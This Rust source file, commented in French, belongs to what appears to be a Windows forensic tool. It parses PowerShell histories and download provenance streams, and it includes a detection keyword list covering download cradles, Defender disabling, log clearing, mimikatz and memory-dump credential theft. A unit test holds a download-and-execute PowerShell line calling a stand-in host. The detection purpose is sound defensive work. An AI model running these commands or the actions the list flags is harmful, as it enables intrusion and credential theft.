//! Traces que la table des signatures reconnaît et que l'analyse de Windows
//! lit aussi : historiques de PowerShell (PSReadLine) et marques de provenance
//! des fichiers téléchargés (flux `Zone.Identifier`, « Mark of the Web »).

use super::super::unix::read_text;
use super::super::{clip, when, Ctx, Group, Key, Row, Section, Table};
use super::Win;

/// Commande PowerShell qui télécharge, s'exécute encodée ou cachée, désarme
/// l'antivirus, efface des traces, vide la mémoire d'un processus, extrait des
/// identifiants ou crée un compte.
fn risky(cmd: &str) -> bool {
    const HINTS: [&str; 36] = [
        "-enc ",
        "-encodedcommand",
        "frombase64string",
        "downloadstring",
        "downloadfile",
        "net.webclient",
        "invoke-webrequest",
        "iwr ",
        "invoke-restmethod",
        "start-bitstransfer",
        "invoke-expression",
        "iex ",
        "iex(",
        "-w hidden",
        "-windowstyle hidden",
        "executionpolicy bypass",
        "-ep bypass",
        "add-mppreference",
        "set-mppreference",
        "disablerealtimemonitoring",
        "vssadmin",
        "wevtutil cl",
        "clear-eventlog",
        "remove-eventlog",
        "mimikatz",
        "sekurlsa",
        "procdump",
        "comsvcs",
        "minidump",
        "reg save",
        "ntdsutil",
        "net user ",
        "new-localuser",
        "localgroup administrators",
        "certutil",
        "bitsadmin",
    ];
    let lower = cmd.to_lowercase();
    HINTS.iter().any(|h| lower.contains(h))
}

/// Historiques PSReadLine de chaque profil (et de SYSTEM) : chaque commande
/// tapée dans PowerShell, dans l'ordre. Le fichier ne date pas ses lignes.
pub(super) fn powershell(ctx: &Ctx, w: &Win) -> Vec<Section> {
    const DIR: &str = "AppData/Roaming/Microsoft/Windows/PowerShell/PSReadLine";
    let mut dirs: Vec<(String, Key)> = w.users.iter().filter_map(|u| Some((u.name.clone(), ctx.child(u.home?, DIR)?))).collect();
    for (who, base) in [("SYSTEM", "/Windows/System32/config/systemprofile"), ("SYSTEM (WOW64)", "/Windows/SysWOW64/config/systemprofile")] {
        if let Some(k) = ctx.find(&format!("{base}/{DIR}")) {
            dirs.push((who.to_string(), k));
        }
    }
    if dirs.is_empty() {
        return Vec::new();
    }
    let mut s = Section::new(
        Group::Execution,
        tr!("Historiques de PowerShell (PSReadLine)", "PowerShell histories (PSReadLine)"),
        tr!("Chaque commande tapée dans une console PowerShell (et dans les hôtes qui s'en servent : ISE, Visual Studio Code), dans \
         l'ordre, par utilisateur. Le fichier ne date pas ses lignes : seule sa date de modification situe la dernière. Une commande \
         effacée de la console reste souvent ici. Sont signalées les commandes qui téléchargent, s'exécutent encodées ou cachées, \
         désarment l'antivirus, effacent des journaux, vident la mémoire d'un processus ou créent un compte.", "Each command typed in a PowerShell console (and in the hosts that use it: ISE, Visual Studio Code), in order, per user. The file does not date its lines: only its modification date places the last one. A command erased from the console often remains here. Flagged commands are those that download, run encoded or hidden, disarm the antivirus, clear logs, dump a process's memory or create an account."),
    );
    let mut t = Table::new(tr!("Commandes", "Commands"), &[tr!("Utilisateur", "User"), tr!("Hôte", "Host"), tr!("Ligne", "Line"), tr!("Commande", "Command")]);
    for (who, dir) in dirs {
        for k in ctx.children(dir) {
            let name = ctx.node(k).name.clone();
            if ctx.node(k).is_dir || !name.to_lowercase().ends_with("_history.txt") {
                continue;
            }
            s.source(ctx, k);
            let Some(text) = read_text(ctx, k, 32 << 20) else { continue };
            let host = name[..name.len() - "_history.txt".len()].to_string();
            s.fact_from(format!("{who} · {host}"), trf!("{} ligne(s), modifié le {} UTC", "{} line(s), modified on {} UTC", text.lines().count(), when(ctx.node(k).modified)), Some(k));
            for (i, line) in text.lines().enumerate().filter(|(_, l)| !l.trim().is_empty()) {
                t.push(Row::new(vec![who.clone(), host.clone(), (i + 1).to_string(), clip(line, 2000)]).from(Some(k)).notable_if(risky(line)));
            }
        }
    }
    s.table(t);
    vec![s]
}

/// Zone d'Internet Explorer et de Windows, en clair.
fn zone(id: &str) -> String {
    match id.trim() {
        "0" => tr!("0 (ordinateur local)", "0 (local computer)").into(),
        "1" => "1 (intranet)".into(),
        "2" => tr!("2 (sites de confiance)", "2 (trusted sites)").into(),
        "3" => "3 (Internet)".into(),
        "4" => tr!("4 (sites sensibles)", "4 (restricted sites)").into(),
        z => z.to_string(),
    }
}

/// Extensions d'un fichier qui s'exécute, ou qui en porte un (image disque, archive).
fn runnable(name: &str) -> bool {
    let ext = name.rsplit_once('.').map(|(_, e)| e.to_lowercase()).unwrap_or_default();
    matches!(
        ext.as_str(),
        "exe" | "dll" | "scr" | "com" | "pif" | "msi" | "msix" | "appx" | "bat" | "cmd" | "ps1" | "vbs" | "vbe" | "js" | "jse" | "wsf" | "hta" | "lnk" | "url" | "iso" | "img" | "vhd" | "vhdx" | "jar" | "zip" | "rar" | "7z" | "one" | "chm" | "docm" | "xlsm"
    )
}

/// Marques de provenance : le flux `Zone.Identifier` que navigateurs et
/// messageries posent sur un fichier téléchargé, avec l'adresse du fichier et
/// de la page d'où il vient (quand l'application les écrit).
pub(super) fn zone_identifiers(ctx: &Ctx, _w: &Win) -> Vec<Section> {
    let mut found: Vec<Key> = Vec::new();
    for &v in &ctx.vols {
        let vol = &ctx.ev.volumes[v];
        for id in 1..vol.catalog.nodes.len() as u32 {
            let n = vol.node(id);
            if !n.is_dir && n.name.len() > 16 && n.name.to_ascii_lowercase().ends_with(":zone.identifier") {
                found.push((v as u16, id));
            }
            if id % 65_536 == 0 && ctx.cancelled() {
                return Vec::new();
            }
        }
    }
    if found.is_empty() {
        return Vec::new();
    }
    let mut s = Section::new(
        Group::Files,
        tr!("Téléchargements (marque de provenance)", "Downloads (provenance mark)"),
        tr!("Windows et les applications posent sur chaque fichier venu d'Internet (navigateur, messagerie, archive extraite) un flux \
         « Zone.Identifier » : la zone d'origine et, souvent, l'adresse du fichier et celle de la page d'où il a été téléchargé. Il \
         suit le fichier tant qu'il reste sur un volume NTFS. Sont signalés les programmes, scripts, raccourcis, images disque et \
         archives venus d'Internet.", "Windows and applications put on each file coming from the Internet (browser, messaging, extracted archive) a “Zone.Identifier” stream: the zone of origin and, often, the address of the file and of the page it was downloaded from. It follows the file as long as it stays on an NTFS volume. Programs, scripts, shortcuts, disk images and archives coming from the Internet are flagged."),
    );
    let mut t = Table::new(tr!("Fichiers marqués", "Marked files"), &[tr!("Créé (UTC)", "Created (UTC)"), tr!("Fichier", "File"), "Zone", tr!("Adresse du fichier", "File address"), tr!("Page d'origine", "Original page"), "Application"]);
    for k in found {
        let Some(text) = read_text(ctx, k, 64 << 10) else { continue };
        let field = |key: &str| text.lines().find_map(|l| l.trim().strip_prefix(key).and_then(|r| r.strip_prefix('='))).unwrap_or("").trim().to_string();
        let name = ctx.node(k).name.clone();
        let file = name.rsplit_once(':').map_or(name.as_str(), |(f, _)| f).to_string();
        let path = ctx.path(k);
        let shown = format!("{}/{file}", path.rsplit_once('/').map_or("", |(d, _)| d));
        let id = field("ZoneId");
        let internet = id.trim().parse::<u32>().is_ok_and(|z| z >= 3);
        let created = ctx.node(k).created;
        s.source(ctx, k);
        t.push(
            Row::new(vec![when(created), shown, zone(&id), field("HostUrl"), field("ReferrerUrl"), field("LastWriterPackageFamilyName")])
                .at(created)
                .from(Some(k))
                .notable_if(internet && runnable(&file)),
        );
    }
    t.sort_recent();
    s.fact(tr!("Fichiers marqués", "Marked files"), t.rows.len().to_string());
    s.table(t);
    vec![s]
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn commandes_et_fichiers_signales() {
        assert!(risky("powershell -enc SQBFAFgA"));
        assert!(risky("IEX (New-Object Net.WebClient).DownloadString('http://x/a.ps1')"));
        assert!(risky("Set-MpPreference -DisableRealtimeMonitoring $true"));
        assert!(!risky("Get-ChildItem C:\\Users"));
        assert!(runnable("facture.pdf.exe") && runnable("x.ISO") && !runnable("photo.jpg"));
        assert_eq!(zone("3"), "3 (Internet)");
    }
}
